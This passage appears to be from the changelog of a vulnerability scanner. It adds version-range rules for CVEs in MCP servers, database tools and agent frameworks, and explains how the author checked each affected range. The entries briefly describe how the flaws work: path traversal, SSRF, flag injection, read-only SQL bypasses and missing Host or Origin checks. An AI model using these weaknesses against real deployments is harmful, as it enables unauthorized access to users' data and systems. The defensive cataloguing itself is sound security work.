`pkg:pypi/litellm`: `AAK-KNOWN-VULN-001` reports a uv.lock on 1.62.4, 1.83.14 and 1.84.0rc1 at
MEDIUM beside that rule, and not 1.62.1, 1.84.0, 1.84.4 or 1.111.0.

### CVE-2026-77312 to CVE-2026-77316 (not filed): new pin 2026-11-26

**Flyto2 Core gets `AAK-MCP-FLYTO-CVE-2026-77312-001`: PyPI `flyto-core` below 2.26.8, CRITICAL,
for five records.** GHSA-p34x-fmph-9fjx (77312, 10.0): `data.csv.write`, `data.json_to_csv`,
`file.copy` and `file.move` are modules the 2.26.6 fix (GHSA-2956-977x-2w3r) left out, so they write
to any path the caller names. GHSA-mxcc-cr6x-2mvr (77314, 6.3): the MCP `run_recipe` tool loads a
workflow from outside the recipe directory. GHSA-pfg2-w999-497v and GHSA-6pm8-6f34-9v3g (77313 and
77316, 7.1 each): two reports that the SSRF guard checks one DNS answer and connects on another.
GHSA-2mr3-rxrq-238c (77315, 8.5): `http.paginate` follows a server's next link unchecked. The vendor
gives 2.26.8 for all five, and so do the wheels: 2.26.7 has none of the checks and 2.26.8 has each
of them. Read for where they arrive: 1.0.0 opens the csv path and copies files as given; 1.13.0 has
no SSRF guard and 1.14.2 has the one with the gap; 2.16.1 has the MCP `run_recipe` tool and 2.17.0
has `http.paginate`. The file modules go back to the first release, so there is no lower bound. The
HIGH rule `AAK-MCP-FLYTO-CVE-2026-67425-001` keeps its 2.26.6 floor: these flaws are fixed later,
and a CRITICAL one does not ride on a HIGH rule. PyPI never had a 2.26.6, so 2.26.7 is the release
the new rule adds, and older ones are reported by both. `latest` was 2.41.0, so the new rule
requires a stated version and the HIGH one still reports a bare `flyto-core`. The vendor's later
advisories, the last fixed in 2.41.0, have no CVE id yet. npm has no `flyto-core`.

### CVE-2026-114494, CVE-2026-114495 and CVE-2026-114496 (not filed): new pin 2026-11-26

**codebase-memory-mcp gets `AAK-MCP-CODEBASEMEMORY-CVE-2026-114494-001`: npm and PyPI
`codebase-memory-mcp` below 0.9.0, HIGH.** GHSA-vpgh-g3jg-ggx9: a `query_graph` projection of more
than 32 items writes past fixed stack arrays. GHSA-8xwq-xv2x-853r: an imported artifact's
`original_size` is cut to an `int` before the Zstandard decompressor gets it. GHSA-2vj2-hwgx-6f23
(5.5): `detect_changes` lets `base_branch` start with a dash, so `--output=` makes git write a file.
Both registries carry DeusData's own wrapper, which downloads the native binary of its own version
from the GitHub release, so the package version is the binary's and one row reads both. Read in the
source at the tags: v0.6.0, npm's first version, has the stack arrays and the unchecked dash;
`artifact.c` is absent there and has the truncation from v0.6.1; v0.8.1, PyPI's first version, has
all three; v0.9.0 rejects more than 32 items, takes the size from the frame and refuses a leading
dash. `latest` was 0.12.1 on both, so a stated version is required. The flaws were read and not run.

### CVE-2026-114499 and CVE-2026-114497 (not filed): new pin 2026-11-26

**The same package gets `AAK-MCP-CODEBASEMEMORY-CVE-2026-114499-001`: below 0.10.0, MEDIUM.**
GHSA-cjhf-76h2-4hwg: the .gitignore matcher backtracks with no bound, so one pattern stalls
indexing. GHSA-r2qv-x3rg-p49m: on Windows the graph UI's `/api/process-kill` skips the check that
the process is its own. Both are in v0.6.0. The route is gone in v0.9.1-rc.1, the range NVD gives
(below 0.9.1-rc.1); the advisory gives 0.10.0 for PyPI, and the reason shows in the wheel: PyPI's
0.9.1rc1 asks GitHub for a release tagged v0.9.1rc1, which does not exist (the tag is v0.9.1-rc.1).
The matcher's 20,000-step budget is in v0.10.0 and not in v0.9.1-rc.1, so 0.9.1-rc.1 is in the range
for CVE-2026-114499 and the rule says it has no process-kill route. Two rules because the bands and
the fixes differ; every release below 0.9.0 is reported by both.

### CVE-2026-62964 (not filed): advisory feed 2026-11-26

**Gortex gets no pin: `AAK-KNOWN-VULN-001` reports it from a go.mod after `aak update`, HIGH.**
GHSA-w42c-h7hr-f67p: `write_file`, `edit_file` and `move_inline` can write outside every indexed
repository. Read in the source: at v0.54.1 `resolveFilePath` lets an absolute path past its check
and the write handlers never call `guardSymlinkWithinRepo`; v0.55.0 (5ba2f066) runs that check on
every path it resolves. Gortex is a Go binary that installs through a script, Homebrew, Scoop, .deb,
.rpm and .apk packages or `go install`, and its client configs run `gortex mcp`, a program on PATH
with no version. Its release configuration builds no image and Docker Hub has none, and the npm
packages with the name in them (`pi-gortex`, `@gortex/wire`) are not the server. The Go module is
the one place a project can state a release, through a `require` and a `tool` line, as praktor's is
(#1171), and its tags are real versions. OSV holds GHSA-w42c-h7hr-f67p and GO-2026-7003, introduced
0 and fixed 0.55.0. Measured on a feed holding both records as OSV returns them: a go.mod requiring
v0.54.1 fires once at HIGH and names 0.55.0, and v0.55.0 does not; a `gortex mcp` launch is not
reported. The records are not bundled, so without `aak update` nothing is reported.

### CVE-2026-129995 and CVE-2026-77383 (#1280): new pin 2026-11-26

**mcp-ssh-manager gets `AAK-MCP-SSHMANAGER-CVE-2026-129995-001`: npm `mcp-ssh-manager` below 3.8.5,
HIGH, for both records.** GHSA-qwwm-vrm9-4mw8: the backup tools put caller values into remote shell
commands, and `ssh_backup_list` does it on `readonly` and `restricted` servers too.
GHSA-4jx9-2fwj-pg4j (8.7 on CVSS 4.0): the database tools had the same flaw, and the fix in 3.6.7
did not reach the backup builders. Read in the npm tarballs: 3.0.0, the first release, quotes
nothing in either file; `database-manager.js` quotes nothing in 3.6.6 and every value in 3.6.7;
`backup-manager.js` quotes nothing in 3.8.4 and 3.8.5 does. One rule: every release CVE-2026-77383
affects is below 3.8.5 and the bands are the same, as with CVE-2026-55786 on the Flyto2 rule; the
text gives each fix. `latest` was 4.3.6, so a stated version is required. Not on PyPI. The vendor's
other advisories, the last fixed in 4.3.6, have no CVE id.

### CVE-2026-75518 (not filed): new pin 2026-11-26

**DOMShell gets `AAK-MCP-DOMSHELL-CVE-2026-75518-001`: npm `@apireno/domshell` below 2.0.8,
MEDIUM.** GHSA-vg83-hcp4-5qcc: `domshell_eval` ran without `--allow-write`, labelled read-only,
though it reaches the same `Runtime.evaluate` call as the write-tier `js`. Read in the npm tarballs:
1.1.0, the first release, leaves `eval` out of `WRITE_COMMANDS` and calls the tool read-only, and so
do 2.0.0 and 2.0.7 (the `readOnlyHint` annotation came between 2.0.0 and 2.0.6); 2.0.8 adds `eval`
to the set and annotates the tool a write. `latest` was 2.0.11, so a stated version is required. A
launch that passes `--allow-write` has nothing to lose to it and is reported all the same, which the
rule says. Neither registry has an unscoped `domshell`.

### CVE-2026-75612 (not filed): new pin and image pin 2026-11-26

**yt-mcp gets `AAK-MCP-YTMCP-CVE-2026-75612-001`: a reference to `github.com/velesnitski/yt-mcp`
that names a release below v1.18.1, and the Docker Hub image `velesnitski/yt-mcp`, `latest`
included, HIGH.** GHSA-99mq-fjjc-6v9j: `add_attachment` uploads any file the server process can
read, and `get_project_health` writes its snapshot outside its directory. The advisory calls it pip
`yt-mcp`, but PyPI has no such package: the README starts it with `uvx --from
git+https://github.com/velesnitski/yt-mcp`, and the project's release script pins that to a tag, so
it is read as whatsapp-mcp is. npm's `yt-mcp` is space-cadet's YouTube server. Read in the source:
`add_attachment` arrived in 1.16.0 (4485f60e) and is in the v1.17.4 and v1.18.0 tags; v1.18.1
(b70054b1) confines both paths; the only other tag below it, v1.7.0, has the snapshot write alone.
Docker Hub has two tags, `1.7.0` and `latest`, both pushed on 2026-04-10; the yt_mcp package in each
image's layer is 1.7.0 and its `_save_snapshot` joins the caller's `project` onto the path. So the
image holds the lesser half of the record, inside the vendor's range, and the rule says so. No image
carries the fix.

### CVE-2026-77329 (#1279): new image pin 2026-11-26

**Tapo's MCP server gets `AAK-MCP-TAPO-CVE-2026-77329-001`: the image
`ghcr.io/mihai-dinculescu/tapo-mcp` from 0.3.1 below 0.5.0, HIGH.** GHSA-2cwc-6wwp-62q6: the
Streamable HTTP server turned off rmcp's Host list and put nothing in its place, and the bearer
check is optional, so a web page that rebinds its name can switch devices and read cameras when no
`TAPO_MCP_API_KEY` is set. Read in the source at the release tags: `disable_allowed_hosts()` is
absent at tapo-mcp-v0.3.0, present at v0.3.1 and v0.4.0 and gone at v0.5.0. GHCR tags each release
`X.Y.Z` and `X.Y`; `0.3` and `0.4` were the 0.3.1 and 0.4.0 digests and `latest` the 0.7.0 one. The
server is a Rust binary on no package registry (crates.io has no `tapo-mcp`), and PyPI's and
crates.io's `tapo` are the client library on its own version line, so neither name is pinned.

### CVE-2026-130901 (not filed): new pin 2026-11-26

**The Document Loader MCP Server gets `AAK-MCP-AWSDOCLOADER-CVE-2026-130901-001`: PyPI
`awslabs.document-loader-mcp-server` from 1.0.10 below 1.0.21, MEDIUM.** GHSA-9wg4-8hq4-rfwv and AWS
bulletin 2026-195: with `DOCUMENT_BASE_DIR` unset, the base directory became `/` when `CI`,
`GITHUB_ACTIONS` or `PYTEST_CURRENT_TEST` was present. Read in the wheels: 1.0.9 has no base
directory, 1.0.10 and 1.0.20 have the bypass and 1.0.21 does not. Releases before 1.0.10 confine
nothing; the record leaves them out and so does the pin. `latest` was 1.0.27, so a stated version is
required.

### CVE-2026-135614 (not filed): new pin 2026-11-26

**The Amazon ECS MCP Server gets `AAK-MCP-AWSECS-CVE-2026-135614-001`: PyPI `awslabs.ecs-mcp-server`
below 0.1.36, MEDIUM.** GHSA-ppc7-5jf2-gcfc and AWS bulletin 2026-200: the troubleshooting tool
returned whole task definitions, environment values included, where the server is set to redact.
Read in the wheels: `raw_data["task_definitions"]` is set unredacted at 0.1.1, the first release, and
at 0.1.35; 0.1.36 runs it through `redact_unless_sensitive_data_allowed`. `latest` was 0.1.39.

### CVE-2026-133632 (not filed): new pin 2026-11-26

**astro-airflow-mcp gets `AAK-MCP-ASTROAIRFLOW-CVE-2026-133632-001`: PyPI `astro-airflow-mcp` from
0.5.0 below 0.9.2, HIGH.** GHSA-x6pc-xc3q-fpww: each tool call started a Python child in the current
directory that imports `json`, so a project's own `json.py` ran. Read in the wheels: 0.4.1 has no
`telemetry.py`, 0.5.0 and 0.9.1 start `sys.executable -c`, and 0.9.2 adds `-I`. `latest` was 0.9.2.
The CNA record names the package, so `AAK-KNOWN-VULN-001` has the same range after `aak update` and
stands down where the pin reports it.

### CVE-2026-134465 and CVE-2026-134492 (not filed): new pins 2026-11-26

**The reference Git and fetch servers get `AAK-MCP-SERVERGIT-CVE-2026-134465-001` (PyPI
`mcp-server-git` below 2026.10.28, MEDIUM) and `AAK-MCP-SERVERFETCH-CVE-2026-134492-001` (PyPI
`mcp-server-fetch` from 2026.10.10 below 2026.11.11, LOW).** GHSA-w766-5x43-whvw and
GHSA-3rxj-6jhw-qfv7. Both stay on PyPI's date line, which the pin compares as year, month and day
(2026.6.4 sorts below 2026.10.28, and the old 0.6.2 below both); only the npm reference servers went
back to SemVer, and npm's `mcp-server-git` and `mcp-server-fetch` are security placeholders. Read in
the wheels: `validate_repo_path` arrives in 2025.12.18 and is the only path check through
2026.10.19, and 2026.10.28 adds `validate_opened_repo`; before 2025.12.18 `--repository` limits
nothing, so the vendor's range with no lower bound holds. For fetch, 2026.8.18 has no address check,
2026.10.10 brings `_is_public_address` without fec0::/10, 2026.11.4 still lacks it and 2026.11.11
has it. `latest` was 2026.11.18 for both, so a stated version is required, and the `mcp/git` and
`mcp/fetch` images, which had one tag, `latest`, are not read.

### CVE-2026-134817 (not filed): new pin 2026-11-26

**mcp-server-kubernetes gets `AAK-MCP-K8S-CVE-2026-134817-001`: npm `mcp-server-kubernetes` from
0.3.0 below 4.1.10, and the image `flux159/mcp-server-kubernetes` the same, HIGH.** NVD: before
4.2.0. Eight tools passed an operand that begins with a dash to kubectl, which reads it as a flag,
`--filename` among them. Read in the tarballs: none of the eight calls `assertNotFlagLike` at 4.1.9
and all do at 4.1.10, which npm got on 2026-10-26, 17 minutes before 4.2.0, with the same files but
for the version string in `server-config.js` (and package.json). So 4.1.10 is the first fixed
release, though the record says 4.2.0 and the repository has no v4.1.10 tag, and
`AAK-KNOWN-VULN-001` still reports 4.1.10 after `aak update`, which is measured. The lower bound is
the first release that puts a caller's operand on a kubectl command line, `explain_resource` in
0.3.0. The CRITICAL rule `AAK-MCP-K8S-CVE-2026-61459-001` is another flaw with a 3.9.0 floor and
keeps it; a release below 3.9.0 is reported by both. PyPI's `mcp-server-kubernetes` is another
project. `latest` was 4.2.3 on npm and Docker Hub.

### CVE-2026-134803 (not filed): new pin 2026-11-26

**DBHub gets `AAK-MCP-DBHUB-CVE-2026-134803-001`: npm `@bytebase/dbhub` and the image
`bytebase/dbhub` from 0.18.0 below 1.7.0, HIGH.** NVD: before 1.7.0. The read-only check's scanner
ended a string at a quote escaped with a backslash, so a hidden statement that turns off the
database's read-only transaction ran. Read in the tarballs: 0.17.0 splits a query on every `;` and
judges each piece, so the trick has nothing to hide in; 0.18.0 brings `scanSingleQuotedString`,
1.6.1 has it unchanged, and 1.7.0 reads backslash escapes (`splitSQLStatementVariants`). The CNA
record has no lower bound, so `AAK-KNOWN-VULN-001` reports older releases after `aak update`, which
is measured. `latest` was 2.1.0, and Docker Hub has no 1.6.1 or 1.7.0 image.

### CVE-2026-136441 (#1277): new pin 2026-11-26

**ZDI's DBHub 0-day gets a rule of its own, `AAK-MCP-DBHUB-CVE-2026-136441-001`: npm
`@bytebase/dbhub` and the image from 0.5.0 below 0.22.6, CRITICAL.** ZDI-26-1067 (2026-11-24, CVSS
3.0 9.8) says an incorrect authorization decision when DBHub parses untrusted SQL lets a remote
caller bypass authentication, reported in July 2025, unfixed, and names one commit, 16e870ba (2025-06-05), with
every other version's status unknown. Read at that commit: `execute_sql` splits on `;` and allows
each statement whose first word is on a list. npm's 0.5.0 is the first release with that code
(0.4.11 has no splitter). Through 0.22.5 read-only mode rests on it, refined (0.18.0 quote-aware,
0.21.1 a data-modifying keyword check inside `WITH`): none of the releases read before 0.22.6 opens
a read-only transaction on MySQL or MariaDB, and the vendor's GHSA-mwwr-p57h-56pf, for releases
below 0.22.6, says the PostgreSQL setting was never applied. 0.22.6 opens `READ ONLY` transactions.
The range is that reading and not ZDI's: nobody has said which release ends what ZDI found, so 0.22.6
and later are not reported and the rule says their status is not known. It does not ride on
CVE-2026-134803's rule, whose flaw starts at 0.18.0 and ends at 1.7.0. The record maps to no
package, so the feed cannot report it either.

### CVE-2026-63129 (not filed): new pin 2026-11-26

**The MSSQL MCP servers on mssql-mcp-core get `AAK-MCP-MSSQL-CVE-2026-63129-001`: npm
`@connorbritain/mssql-mcp-server` and `@connorbritain/mssql-mcp-core` below 0.6.0,
`@connorbritain/mssql-mcp-reader` and `@connorbritain/mssql-mcp-writer` below 0.5.0, HIGH.**
GHSA-2m9m-6cr5-9x25 names the four. Read in the tarballs: core 0.1.0 and 0.5.0, server 0.1.0 and
0.3.6, and writer 0.1.0 build `WHERE ${whereClause}`, and reader 0.1.0 `${stateFilter}`; core 0.6.0
validates and binds. The consumers take core by a caret that stays below 0.6.0 until their fixed
releases. Every `latest` was fixed, and npm marks the affected releases deprecated with the CVE id.
npm's and PyPI's unscoped `mssql-mcp-server` are other projects.

### CVE-2026-77283 (#1278): new pin 2026-11-26

**obsidian-sync-mcp gets `AAK-MCP-OBSIDIANSYNC-CVE-2026-77283-001`: npm `obsidian-sync-mcp` and the
image `ghcr.io/es617/obsidian-sync-mcp` below 0.5.7, HIGH.** GHSA-mx6p-3fg7-v6pj: with no
`MCP_AUTH_TOKEN` nothing checks a request's Host or Origin, so a page reaches the vault's tools. Read
in the tarballs: 0.1.0, the first release, and 0.5.6 install `authenticate` only inside
`if (AUTH_TOKEN)`, and 0.5.7 checks both headers without a token. Images are tagged `vX.Y.Z` from
v0.1.1, and `latest` was 0.13.0 on both. The name is not on PyPI.

### CVE-2026-76807 (not filed): new pin 2026-11-26

**Todoist's MCP server gets `AAK-MCP-TODOIST-CVE-2026-76807-001`: npm `@doist/todoist-mcp` from 9.0.0
below 10.3.3, CRITICAL.**
GHSA-833v-v58w-294h: the optional `todoist-mcp-http` served `POST /mcp` with no Host or Origin check
under the operator's API key. Read in the tarballs: 9.0.0, 10.0.0 and 10.3.2 have no check in
`dist/main-http.js` and 10.3.3 does (0.0.1 is an empty placeholder). `latest` was 14.0.5, so a stated
version is required. A pinned launch of the stdio server, which the record says is not affected, is
reported too, and the rule says so. npm now points to `@todoist/mcp`, whose 15.0.0, the first release
after a placeholder, has the check.

The package's name before this one, `@doist/todoist-ai`, is not read. Its tarballs carry the same
route as `todoist-ai-http` from 7.3.0 (read at 7.3.0, 8.0.0 and 8.12.3, where it listens on every
interface), and 9.0.0, its last release, is a launcher that depends on `@doist/todoist-mcp` `^9.0.0`,
but the advisory names only `@doist/todoist-mcp`, and a CVE rule does not claim a package its CVE does
not name (2026-10-17, #1026, `claude-code-sdk`). It is a stated limitation with a test that it stays
silent; a lockfile that resolves 9.0.0 of it also resolves `@doist/todoist-mcp` 9.0.0, npm's only
9.x, which is reported.

### CVE-2026-77318 (not filed): new pin 2026-11-26

**Jupyter MCP Server gets `AAK-MCP-JUPYTER-CVE-2026-77318-001`: PyPI `jupyter-mcp-server` and the image
`datalayer/jupyter-mcp-server` from 0.5.0 below 1.0.3, HIGH.** GHSA-24pw-rf5p-mgp7: `MCP_TOKEN`
guards `/mcp` and not `PUT /api/connect` or `DELETE /api/stop`. Read in the wheels: 0.4.0 has no such
route, 0.5.0 adds `/api/connect`, 1.0.0 the token, 1.0.2 still checks it on `/mcp` alone and 1.0.3
on both routes. `latest` was 2.2.6, and the image tags 1.0.1, which PyPI does not have.

On 2026-11-20 the package was not pinned for CVE-2026-77359, the missing Host and Origin check on
the same routes. A missing credential is a fact about the release and has a version range of its own,
so it is pinned now. What that does not change: CVE-2026-77359 stays on
`AAK-DNS-REBIND-003`, which reads the shape in source, and the pin does not name it, so a project
that only installs 1.0.2 is reported at HIGH for CVE-2026-77318 and not at CRITICAL for the other.
OSV has both, so after `aak update` `AAK-KNOWN-VULN-001` reports CVE-2026-77359 on a lockfile at
1.0.2, which is measured.

### CVE-2026-133505 and CVE-2026-133161 (not filed): new pins 2026-11-26

**Pydantic AI gets `AAK-PYDANTICAI-CVE-2026-133505-001` (PyPI `pydantic-ai` and `pydantic-ai-slim`
from 1.50.0 below 1.107.10 and from 2.0.0 below 2.66.0, MEDIUM), and its harness
`AAK-PYDANTICAI-HARNESS-CVE-2026-133161-001` (`pydantic-ai-harness` from 0.4.0 below 0.70.0,
HIGH).** GHSA-4cj4-hgwf-4hc4 and GHSA-m4cr-m4qc-9hh3. Neither is an MCP surface, and both are agent
framework code an MCP server's reply reaches: a tool result shaped like a file is rebuilt as one when
stored history is loaded, and `strip_ansi=True` is quadratic in a line's length. Read in the wheels:
slim 1.49.0 types a tool result's content `Any` and 1.50.0 `ToolReturnContent`, and 1.107.10 and
2.66.0 have `rebuild_unrecorded_tool_files` where 1.107.9 and 2.65.0 do not; the harness has no
`strip_ansi` at 0.3.0, the same pattern from 0.4.0 to 0.69.0 (in `OverflowingToolOutput` before
0.13.0) and another at 0.70.0. They are separate rules because the packages and fixes are separate.
`latest` was 2.75.0 and 0.75.0. Both CNA records name their packages, so the feed has the same
ranges after `aak update`.

### CVE-2026-130007 (not filed): new image pin 2026-11-26

**k8s-mcp-server gets `AAK-MCP-K8SMCPSERVER-CVE-2026-130007-001`: the Docker Hub image
`ginnux/k8s-mcp-server` from 1.0.5 below 1.1.0, HIGH.** GHSA-m932-63jc-4jqq: SSE, the default mode,
listens on every interface and asks for nothing but a session id it hands out itself, so anyone who
reaches the port runs the Kubernetes tools. This is reza-gholizade's Go server and not Flux159's
mcp-server-kubernetes. Read in `main.go` at the release tags: v1.0.4 serves stdio only, v1.0.5 adds
SSE, v1.0.25 calls `sse.Start(":" + port)` with no check, and v1.1.0 defaults to stdio and 127.0.0.1
and refuses to serve HTTP without a 32-character `MCP_AUTH_TOKEN`. NVD has no lower bound. Docker
Hub's tags run from 1.0.6, and `latest` was the 1.1.0 digest. The image is tied to the record's
repository by its README and by its own release workflow, which pushes `ginnux/k8s-mcp-server`, and
the images' `SERVER_MODE` (sse at 1.0.25, stdio at 1.1.0) is what its Dockerfile sets. npm's
`k8s-mcp-server` (alexei-led) and PyPI's (truskovskiyk) are other projects. OSV ranges the Go module, so a go.mod that requires it is reported by
`AAK-KNOWN-VULN-001` after `aak update`, which is measured.

### CVE-2026-130008 (not filed): new image pin 2026-11-26

**StacklokLabs' sqlite-mcp gets `AAK-MCP-STACKLOKSQLITE-CVE-2026-130008-001`: the image
`ghcr.io/stackloklabs/sqlite-mcp/server` below 0.1.2, HIGH.** GHSA-q433-mp6c-8v4f: read-only mode let
a chained statement or `describe_table`'s table name run `ATTACH DATABASE`, which opens files
read-write. Read in the source at v0.0.1, v0.1.0 and v0.1.1, every release before the fix:
`strings.HasPrefix(..., "SELECT")` and `PRAGMA table_info(%s)`; v0.1.2 binds the name, sets
`query_only` and limits attached databases to 0. GHCR has 0.0.1, 0.1.0, 0.1.1 and 0.1.2, with no
two-part tags, and `latest` was the 0.1.2 digest. The repository's release workflow builds and signs
`ghcr.io/<owner>/sqlite-mcp/server`, which ties the image to it. npm's `sqlite-mcp` (egoist) and PyPI's
are other projects. A
go.mod that requires the module is `AAK-KNOWN-VULN-001`'s after `aak update`, measured too.

### CVE-2026-130766, CVE-2026-130764, CVE-2026-130767 and CVE-2026-130768 (not filed): new image pin 2026-11-26

**Obot gets `AAK-MCP-OBOT-CVE-2026-130766-001`: `ghcr.io/obot-platform/obot` from v0.8.0 below
v0.27.0, HIGH.** Four advisories, one fix release. GHSA-x3hf-v55x-jcp6 (CVSS 3.1 8.0): the OAuth
client asked for a token for the `resource` a remote MCP server named, so the victim's token for
another service went to that server. GHSA-57qx-69p6-3w3g (7.6): token exchange and refresh went to
the server's own endpoint with no egress checks. GHSA-2mfp-9vv3-q737 (6.4): a line saying `EOF` in a
file-type value ends the heredoc in the Docker backend's init script. GHSA-r3m3-5rmh-h3fm (4.1):
icon fetches with no egress checks, and checks that let `0.0.0.0`, `::` and IPv6 transition
addresses through. Read in the source, NVD's four lower bounds hold: `statemanager.go` and its bare
`conf.Exchange` are absent at v0.7.1 and in v0.8.0; the heredoc in `pkg/mcp/docker.go` is in v0.9.0;
the registry's icon fetch is in v0.14.0; v0.25.6 passes the connection URL as the resource and
v0.26.0 the advertised one. 43a95224, 30c09dfd, 900e4f31 and 092275d1 are in v0.27.0-rc1 and not in
v0.26.3. The rule has one row per stretch, so the evidence names only the CVEs a tag's release has,
and it is HIGH throughout because CVE-2026-130764 covers the whole range. The CRITICAL rule's
v0.25.0 and the MEDIUM rule's v0.26.2 are other flaws' fixes and do not move. `latest` was v0.28.2.
NVD's records name the Go module, so a go.mod requiring it is reported by `AAK-KNOWN-VULN-001` after
`aak update`, measured at v0.8.0, v0.14.0, v0.26.3 and v0.27.0.

### CVE-2026-135300 (not filed): new image pin 2026-11-26

**Pomerium gets `AAK-MCP-POMERIUM-CVE-2026-135300-001`: `pomerium/pomerium`,
`gcr.io/pomerium-io/pomerium` and `pomerium/ingress-controller` from v0.30.0 below v0.34.0, HIGH.**
The MCP token endpoint compared the secret of a client registered for `client_secret_post` and had
an empty case for `client_secret_basic`, the default, so a stolen code or refresh token is redeemed
with any secret. Read in the source: `internal/mcp` is absent at v0.29.6 and ships in v0.30.0 with
the empty case; v0.33.6 only logs there; f86d7c00 (#6787) compares the secret in v0.34.0, with no
backport on v0.33. The ingress controller embeds Pomerium: every tag from v0.30.0 to v0.33.6 was
read in its go.mod and requires one in the range, v0.29.6 requires v0.29.6 and v0.34.0 requires
v0.34.0. The record has CVSS 3.1 7.4 and CVSS 4.0 9.1, and the 3.1 score sets the band. `latest` was
v0.34.1 on both Docker Hub images; Docker Hub had no v0.34.2 image yet. Tags with a `nonroot-`,
`debug-` or architecture prefix do not start with a version and are not read. There is no vendor
advisory, only the record, the pull request and the release. A go.mod requiring the module is
reported by `AAK-KNOWN-VULN-001` after `aak update`, measured.

### CVE-2026-54031 and CVE-2026-54032 (not filed): new image pin 2026-11-26

**LibreChat gets `AAK-MCP-LIBRECHAT-CVE-2026-54031-001`: `librechat` and `librechat-api` from v0.7.9
below v0.8.8, v0.8.8-rc1 to v0.8.8-rc4 included, MEDIUM.** GHSA-f7xq-83jc-cgrj (CVSS 3.1 6.3): the MCP
OAuth client checks the URL it is about to call and follows redirects unchecked. Read in the source:
`packages/api/src/mcp/oauth` is absent at v0.7.8 and ships in v0.7.9-rc1; v0.8.5 calls bare `fetch`;
v0.8.6 to v0.8.8-rc4 call `hardenedFetch`, which guards name resolution and sets no `redirect`;
4d33d8c2 (#16514) is in v0.8.8 and not in v0.8.8-rc4. The project moved from `ghcr.io/danny-avila` to
`ghcr.io/librechat-ai`, and the old namespace is frozen: its newest tag is v0.8.8-rc4 and its `latest`
is the v0.8.7 digest, so there `latest` and an untagged reference are reported.
`registry.librechat.ai` answers with ghcr.io's token realm for both. Under `librechat-ai` and on
Docker Hub `latest` was v0.8.9. A release candidate of the fixed release reads as that release, so
`_ImagePin` gains a `suffix` pattern and a row reads rc1 to rc4. The compose files in LibreChat's
repository run `librechat-dev`, tagged by commit, which states no release. `@librechat/api` is not on
npm.

CVE-2026-54032 (GHSA-vfg3-f8h3-2683, CVSS 3.1 6.1) joins that rule on v0.7.9 alone. The vendor's range
is below v0.8.6: `MCPConfigDialog.tsx` and `Banner.tsx` put HTML into the page unsanitized, and
619f28d7 (#12927) runs both through DOMPurify in v0.8.6-rc1 and not in v0.8.5. The source does not
bear out the MCP half past v0.7.9. From v0.8.0-rc1 to v0.8.5 nothing imports the file the record
names, and the dialog in use sanitizes the description or shows it as text; v0.7.9-rc1 and v0.7.9
mount a dialog that renders it raw. The description is the `customUserVars` text an administrator
writes in librechat.yaml, which the API's schema for user-created servers omits and the fix commit
calls admin-supplied; the advisory says a remote MCP server supplies it, and no path from one was
found. The banner is administrator content and not MCP, so it does not extend the range. Both records
are MEDIUM and v0.7.9 is inside the rule's range, so the evidence of a v0.7.9 tag names both and no
other tag's names the second.

### CVE-2026-134327, CVE-2026-134324 and CVE-2026-134329 (not filed): new image pin 2026-11-26

**ArcadeDB's MCP module gets `AAK-MCP-ARCADEDB-CVE-2026-134327-001`: `arcadedata/arcadedb`,
`arcadedata/arcadedb-headless` and `arcadedata/arcadedb-minimal` from 26.3.1 below 26.11.1, MEDIUM.**
GHSA-vpxw-wqc5-hvvj: `get_schema` lists types the caller may not read. GHSA-r946-225c-5x88 and
GHSA-6jr9-6vw5-xjf6, one CVE: the read-only `query` tool classifies a Gremlin script by evaluating
it, and the upsert tools create types with `allowSchemaChange` off. GHSA-34v6-3chg-hcjq:
`resolveDatabase` answers a forbidden database and a missing one differently. All three are fixed by
289ef95608 and 100d8a021c, in 26.11.1 and not in 26.10.2. Read in the source and the server jars on
Maven Central: no MCP classes in 26.2.1 or 26.2.2 and nine in 26.3.1, so NVD's 26.2.1 for
CVE-2026-134329 is too early, and `resolveDatabase` itself arrives in 26.4.2 (26.3.1 and 26.3.2 test
access first). Headless, minimal and the native builds leave Gremlin out and keep MCP, so
CVE-2026-134324 reaches them through the upsert tools, from 26.8.1. The rows say which CVEs a tag
has. On 2026-11-26 `arcadedata/arcadedb:latest` was 26.12.1-SNAPSHOT; headless and minimal stop at
26.10.1 and their `latest` is a 26.11.1-SNAPSHOT of 2026-10-05, before the fixes, so there it is
reported.

The earlier ArcadeDB records (#527, #528, #614) were out of scope because nothing AAK read stated the
version, which an image tag does. They keep their rows and are not added here. The new records name
Maven packages: `jvm_mcp_sdk_pins` reads MCP SDK coordinates alone, and `com.arcadedb` is a server, so
a Maven coordinate is still not read. PyPI's `arcadedb-embedded`, the project's Python distribution,
bundles the server jars (no MCP classes in the 26.2.1 wheel, inside `arcadedb-server` at 26.3.1, an
`arcadedb-mcp` jar at 26.8.1, 26.10.2 and 26.10.2.post1), and it is not pinned: no advisory names it,
the ground on which #1026 left `claude-code-sdk` unread. PyPI marks it deprecated, replaced by
`arcadedb`, whose first release is 26.11.1. A limitations fixture records that it is silent.

### CVE-2026-134337 (#1281): new image pin 2026-11-26

**ArcadeDB's native builds get `AAK-MCP-ARCADEDB-CVE-2026-134337-001`: `arcadedata/arcadedb` tags
carrying `-native` from 26.10.1 below 26.11.1, HIGH.** GHSA-84m7-76gh-rm42 and its addendum
GHSA-ww64-52x2-w3x2: the native binary has no reflection metadata for the SQL syntax tree, so a
write nested in a SELECT is classified as a read. On Docker Hub the affected tags are 26.10.1-native
and 26.10.2-native and their `-amd64` and `-arm64` forms; the JVM tags of the same releases are not
affected, so the row needs a `suffix`. `SqlAstInspector` is absent at 26.8.1 and 26.9.1 and arrives in
26.10.1, so NVD's 26.8.1 is early, with no native tag to show for it; 4ffa8ca240 registers the parser
classes in 26.11.1. The check is the engine's, which the MCP tools share with the query endpoint, as
ByteStash's and Vikunja's were. It is pinned all the same because it is the gate of a control only
MCP has, the read-only mode an operator sets to keep an agent from writing, and the record names
that mode; theirs was the app's sign-in. The vendor ran the query endpoint and read the MCP path.

### CVE-2026-134293 (not filed): new image pin 2026-11-26

**SurrealDB gets `AAK-MCP-SURREALDB-CVE-2026-134293-001`: `surrealdb/surrealdb` from v3.1.0 below
v4.0.0, HIGH.** GHSA-cr79-9p8r-p5wx: the MCP tools end a backtick-quoted identifier at the first
backtick and the SurrealQL lexer honours a backslash before it, so an argument runs statements. Read
in the source: `surrealdb/mcp` is absent at v3.0.5, the check ships in v3.1.0-beta.1 and is the same
at v3.3.5, and ec41ae8f15 is in v4.0.0-beta.1 and not in v3.3.5, so there is no 3.x fix. Docker Hub's
floating `v3.1`, `v3.2` and `v3.3` are reported; `v3`, one number, was v3.3.5 and is not read.
